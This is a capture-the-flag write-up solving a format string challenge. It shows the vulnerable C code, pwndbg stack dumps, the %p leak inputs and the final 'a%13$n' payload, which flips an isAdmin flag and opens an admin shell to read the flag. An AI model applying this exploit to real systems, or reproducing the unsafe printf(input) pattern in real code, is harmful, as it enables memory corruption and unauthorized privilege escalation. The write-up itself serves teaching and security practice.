# Solution

We are given a C source code file, where we can quickly see our end goal:
```c
if (admin->isAdmin) {
    puts("Logged in as admin.");
    adminShell();
}
```
If we can set `admin->isAdmin` then we win. Unfortunately `build.sh` shows that the binary is compiled with `DISALLOW_ADMIN` set, so this will always be set to zero.
```c
int checkIsAdmin() {
#ifdef DISALLOW_ADMIN
    return 0;
#else
    return authenticateAdmin();
#endif
}

int main(int argc, char* argv[]) {
  ...
  admin_t* admin = malloc(sizeof(admin_t));
  admin->isAdmin = checkIsAdmin();
  ...
}
```
Later in `main`, however, we can see user input being passed directly to `printf`!
```c
fgets(input, sizeof(input), stdin);
puts("Name set to:");
printf(input);
```
This is very unsafe! We can then pass a user input like "%p%p%p%p%p%p%p%p%p%p" to print a bunch of values from registers, followed by the stack (as per the x86_64 calling convention).
```bash
$ ./vuln 

▄▄▄▄  ▗▞▀▚▖ ▄▄▄ ▗▄▄▖▗▄▄▄▖▗▖  ▗▖▗▄▄▄▖▗▄▄▄▖▗▄▄▖ 
█   █ ▐▛▀▀▘█   ▐▌   ▐▌   ▐▛▚▖▐▌  █  ▐▌   ▐▌ ▐▌
█▄▄▄▀ ▝▚▄▄▖█   ▐▌   ▐▛▀▀▘▐▌ ▝▜▌  █  ▐▛▀▀▘▐▛▀▚▖
█              ▝▚▄▄▖▐▙▄▄▖▐▌  ▐▌  █  ▐▙▄▄▖▐▌ ▐▌
▀      Debugging Service v0.1.4               
- - - - - - - - - - - - - - - - - - - - - - - 
 For remotely tracking device battery levels  
----------------------------------------------

Enter your name (this will be added to debug logs).
%p%p%p%p%p%p%p%p%p%p
Name set to:
0x10x10x7fe8aa8503000x42f26e5(nil)0x7fff3102bcb80x1000000000x70257025702570250x70257025702570250xa70257025
---------------------
Enter device ID to connect to:
asdf
Device not found...
```
A pointer to the `admin` object should be stored on the stack when `printf` is called, so we can actually leak the heap address of `admin`! Lets open this in pwndbg, set a breakpoint at the `printf` call and see where it is on the stack.
```
$ pwndbg
[...]
pwndbg> disas main
Dump of assembler code for function main:
   0x0000000000401197 <+0>:	push   rbp
   [...]
   0x0000000000401210 <+121>:	mov    eax,0x0
   0x0000000000401215 <+126>:	call   0x401050 <printf@plt>
   0x000000000040121a <+131>:	mov    rax,QWORD PTR [rbp-0x8]
   [...]
   0x00000000004012ae <+279>:	ret
End of assembler dump.
pwndbg> b *main+126
Breakpoint 1 at 0x401215
pwndbg> r
Starting program: /home/justjay/Documents/ctf/percenter-test/vuln 
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

▄▄▄▄  ▗▞▀▚▖ ▄▄▄ ▗▄▄▖▗▄▄▄▖▗▖  ▗▖▗▄▄▄▖▗▄▄▄▖▗▄▄▖ 
█   █ ▐▛▀▀▘█   ▐▌   ▐▌   ▐▛▚▖▐▌  █  ▐▌   ▐▌ ▐▌
█▄▄▄▀ ▝▚▄▄▖█   ▐▌   ▐▛▀▀▘▐▌ ▝▜▌  █  ▐▛▀▀▘▐▛▀▚▖
█              ▝▚▄▄▖▐▙▄▄▖▐▌  ▐▌  █  ▐▙▄▄▖▐▌ ▐▌
▀      Debugging Service v0.1.4               
- - - - - - - - - - - - - - - - - - - - - - - 
 For remotely tracking device battery levels  
----------------------------------------------

Enter your name (this will be added to debug logs).
%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p
Name set to:

Breakpoint 1, 0x0000000000401215 in main ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]─────────────────────────────────────────────────────────────────
 RAX  0
 [...]
 RIP  0x401215 (main+126) ◂— call printf@plt
──────────────────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────────────────────────────────────
 ► 0x401215 <main+126>    call   printf@plt                  <printf@plt>
        format: 0x7fffffffe130 ◂— '%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p\n'
        vararg: 1
 
   0x40121a <main+131>    mov    rax, qword ptr [rbp - 8] <===== !!!! This loads the admin object to check admin->isAdmin! Remember rbp-8! !!!!
   0x40121e <main+135>    mov    eax, dword ptr [rax]
   [...]
───────────────────────────────────────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffe120 —▸ 0x7fffffffe278 —▸ 0x7fffffffe4f4 ◂— '/home/justjay/Documents/ctf/percenter-test/vuln'
[...]
07:0038│-008 0x7fffffffe158 —▸ 0x4056b0 ◂— 0
─────────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────────────────────────────────────
 ► 0         0x401215 main+126
  [...]
   3         0x4010b1 _start+33
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> set telescope-skip-repeating-val off
Set whether to skip repeating values of the telescope command to 'off'.
pwndbg> stack 32
00:0000│ rsp 0x7fffffffe120 —▸ 0x7fffffffe278 —▸ 0x7fffffffe4f4 ◂— '/home/justjay/Documents/ctf/percenter-test/vuln'
01:0008│-038 0x7fffffffe128 ◂— 0x100000000
02:0010│ rdi 0x7fffffffe130 ◂— '%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p\n'
03:0018│-028 0x7fffffffe138 ◂— '%p%p%p%p%p%p%p%p%p%p%p\n'
04:0020│-020 0x7fffffffe140 ◂— '%p%p%p%p%p%p%p\n'
05:0028│-018 0x7fffffffe148 ◂— 0xa702570257025 /* '%p%p%p\n' */
06:0030│-010 0x7fffffffe150 ◂— 0
07:0038│-008 0x7fffffffe158 —▸ 0x4056b0 ◂— 0
08:0040│ rbp 0x7fffffffe160 ◂— 1
09:0048│+008 0x7fffffffe168 —▸ 0x7ffff7df524a (__libc_start_call_main+122) ◂— mov edi, eax
0a:0050│+010 0x7fffffffe170 ◂— 0
0b:0058│+018 0x7fffffffe178 —▸ 0x401197 (main) ◂— push rbp
0c:0060│+020 0x7fffffffe180 ◂— 0x100000000
0d:0068│+028 0x7fffffffe188 —▸ 0x7fffffffe278 —▸ 0x7fffffffe4f4 ◂— '/home/justjay/Documents/ctf/percenter-test/vuln'
0e:0070│+030 0x7fffffffe190 —▸ 0x7fffffffe278 —▸ 0x7fffffffe4f4 ◂— '/home/justjay/Documents/ctf/percenter-test/vuln'
0f:0078│+038 0x7fffffffe198 ◂— 0x25ed11de7e56c1bb
10:0080│+040 0x7fffffffe1a0 ◂— 0
11:0088│+048 0x7fffffffe1a8 —▸ 0x7fffffffe288 —▸ 0x7fffffffe524 ◂— 'SHELL=/bin/bash'
12:0090│+050 0x7fffffffe1b0 —▸ 0x403e00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401140 (__do_global_dtors_aux) ◂— endbr64 
13:0098│+058 0x7fffffffe1b8 —▸ 0x7ffff7ffd020 (_rtld_global) —▸ 0x7ffff7ffe2e0 ◂— 0
14:00a0│+060 0x7fffffffe1c0 ◂— 0xda12ee21bcb4c1bb
15:00a8│+068 0x7fffffffe1c8 ◂— 0xda12fe60da50c1bb
16:00b0│+070 0x7fffffffe1d0 ◂— 0
17:00b8│+078 0x7fffffffe1d8 ◂— 0
18:00c0│+080 0x7fffffffe1e0 ◂— 0
19:00c8│+088 0x7fffffffe1e8 —▸ 0x7fffffffe278 —▸ 0x7fffffffe4f4 ◂— '/home/justjay/Documents/ctf/percenter-test/vuln'
1a:00d0│+090 0x7fffffffe1f0 —▸ 0x7fffffffe278 —▸ 0x7fffffffe4f4 ◂— '/home/justjay/Documents/ctf/percenter-test/vuln'
1b:00d8│+098 0x7fffffffe1f8 ◂— 0x90110de470769500
1c:00e0│+0a0 0x7fffffffe200 ◂— 0xd /* '\r' */
1d:00e8│+0a8 0x7fffffffe208 —▸ 0x7ffff7df5305 (__libc_start_main+133) ◂— mov r15, qword ptr [rip + 0x1aac6c]
1e:00f0│+0b0 0x7fffffffe210 —▸ 0x401197 (main) ◂— push rbp
1f:00f8│+0b8 0x7fffffffe218 —▸ 0x403e00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401140 (__do_global_dtors_aux) ◂— endbr64 
pwndbg> ni
0x10x10x7ffff7ec63000x4056ef(nil)0x7fffffffe2780x1000000000x70257025702570250x70257025702570250x70257025702570250xa702570257025(nil)0x4056b00x10x7ffff7df524a
```
Note that the instruction disassembly shows that, when `printf` is called, our `admin` object lives at `rbp-8`. Dumping the stack right before we run `printf`, we can see `07:0038│-008 0x7fffffffe158 —▸ 0x4056b0 ◂— 0`, meaning that `0x4056b0` is the address of the object.\
The bottom line in the above block is the output after inputting a format string `%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p`, which prints out 15 values from the stack in hexadecimal. Near the end of the dump, we can see that the 13th value printed is our best friend `0x4056b0`. We can verify this by passing in the format string `%13$p`, which prints the 13th 'argument' to `printf`.
```
$ ./vuln 

▄▄▄▄  ▗▞▀▚▖ ▄▄▄ ▗▄▄▖▗▄▄▄▖▗▖  ▗▖▗▄▄▄▖▗▄▄▄▖▗▄▄▖ 
█   █ ▐▛▀▀▘█   ▐▌   ▐▌   ▐▛▚▖▐▌  █  ▐▌   ▐▌ ▐▌
█▄▄▄▀ ▝▚▄▄▖█   ▐▌   ▐▛▀▀▘▐▌ ▝▜▌  █  ▐▛▀▀▘▐▛▀▚▖
█              ▝▚▄▄▖▐▙▄▄▖▐▌  ▐▌  █  ▐▙▄▄▖▐▌ ▐▌
▀      Debugging Service v0.1.4               
- - - - - - - - - - - - - - - - - - - - - - - 
 For remotely tracking device battery levels  
----------------------------------------------

Enter your name (this will be added to debug logs).
%13$p
Name set to:
0x60416b0
---------------------
Enter device ID to connect to:
```
The address is different as we've restarted the program, but this is in fact the address of `admin`. Now we just need to overwrite the value at this address with a one (or anything nonzero!), as the `admin_t` struct contains only the `isAdmin` `int`.
```c
typedef struct {
    int isAdmin;
} admin_t;
```
Format string vulnerabilities are especially dangerous because they not only allow you to peak at memory, you can also overwrite it! The `%n` format specifier will write the number of bytes already processed by `printf` to an argument - if you haven't seen this before there are good explanantions on google.

## Final Solution
So, if we pass a string like `a%13$n`, we will process the letter `a`, then write the value `1` to the address at position 13! Let's give it a shot.
```c
$ nc localhost 2457

▄▄▄▄  ▗▞▀▚▖ ▄▄▄ ▗▄▄▖▗▄▄▄▖▗▖  ▗▖▗▄▄▄▖▗▄▄▄▖▗▄▄▖ 
█   █ ▐▛▀▀▘█   ▐▌   ▐▌   ▐▛▚▖▐▌  █  ▐▌   ▐▌ ▐▌
█▄▄▄▀ ▝▚▄▄▖█   ▐▌   ▐▛▀▀▘▐▌ ▝▜▌  █  ▐▛▀▀▘▐▛▀▚▖
█              ▝▚▄▄▖▐▙▄▄▖▐▌  ▐▌  █  ▐▙▄▄▖▐▌ ▐▌
▀      Debugging Service v0.1.4               
- - - - - - - - - - - - - - - - - - - - - - - 
 For remotely tracking device battery levels  
----------------------------------------------

Enter your name (this will be added to debug logs).
a%13$n
Name set to:
a
Logged in as admin.
ls
flag.txt  vuln
cat flag.txt
disorientation{%z%o%0%w%3%e_m4m4!}
```
There's our flag!
